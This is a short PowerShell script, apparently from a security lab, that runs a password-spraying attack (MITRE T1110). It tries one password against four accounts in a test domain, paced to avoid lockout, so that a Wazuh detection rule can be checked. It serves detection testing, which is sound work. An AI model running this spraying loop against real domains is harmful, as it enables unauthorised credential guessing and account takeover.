# Attack 1 - Password Spraying (MITRE T1110)
# Lab use only, in an isolated environment, against test accounts.
# One password is tried against many accounts, so no account locks out.
# Generates failed-logon events (4625) on the DC -> Wazuh rule 60204.

Add-Type -AssemblyName System.DirectoryServices.AccountManagement
$ctx = New-Object System.DirectoryServices.AccountManagement.PrincipalContext('Domain','testlab.local')

foreach ($u in "cemal","ayse","mehmet","adm-cemal") {
    $result = $ctx.ValidateCredentials($u, 'Yaz2026!')   # deliberately wrong password
    Write-Host "$u : $result"
    Start-Sleep -Seconds 2
}
